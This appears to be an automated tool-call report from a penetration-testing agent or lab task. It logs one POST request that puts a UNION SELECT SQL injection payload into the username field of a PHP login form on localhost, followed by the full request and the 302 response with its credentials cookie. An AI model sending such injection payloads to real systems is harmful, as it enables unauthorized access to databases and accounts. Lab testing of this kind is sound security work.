# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-2-2
- **Identifier**: sqli_union_select
- **Call ID**: 3KY0qgnyGq0K9GHB7JAafKYgKuZ

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
https: auto
method: POST
post-params: username=admin' UNION SELECT 1,2,3-- -&password=1
redirect-times: 0
show-request: "yes"
timeout: 10
url: http://127.0.0.1:32797/index.php
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (POST http://127.0.0.1:32797/index.php)
[info] request packet (304 bytes):
POST /index.php HTTP/1.1
Host: 127.0.0.1:32797
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/x-www-form-urlencoded
Content-Length: 55

username=admin%27+UNION+SELECT+1%2C2%2C3--+-&password=1
[info] remote 127.0.0.1:32797 is open
[info] dns: 163ns, connect: 222.975µs, server: 833.211µs, total: 1.483868ms
[info] response: HTTP/1.1 302 Found (body size: 0)
[info] request packet [size:304] saved to /home/djx/yakit-projects/temp/http-request-4267404881.txt
[info] response packet [size:325] saved to /home/djx/yakit-projects/temp/http-response-671618762.txt
[info] response packet (325 bytes):
HTTP/1.1 302 Found
Date: Tue, 08 Dec 2026 11:49:46 GMT
Server: Apache/2.4.25 (Debian)
X-Powered-By: PHP/5.6.40
Set-Cookie: creds=YToyOntzOjg6InVzZXJuYW1lIjtzOjI5OiJhZG1pbicgVU5JT04gU0VMRUNUIDEsMiwzLS0gLSI7czo4OiJwYXNzd29yZCI7czoxOiIxIjt9
Location: index.php
Content-Type: text/html; charset=UTF-8
Content-Length: 0


``````````

## STDERR

(empty)
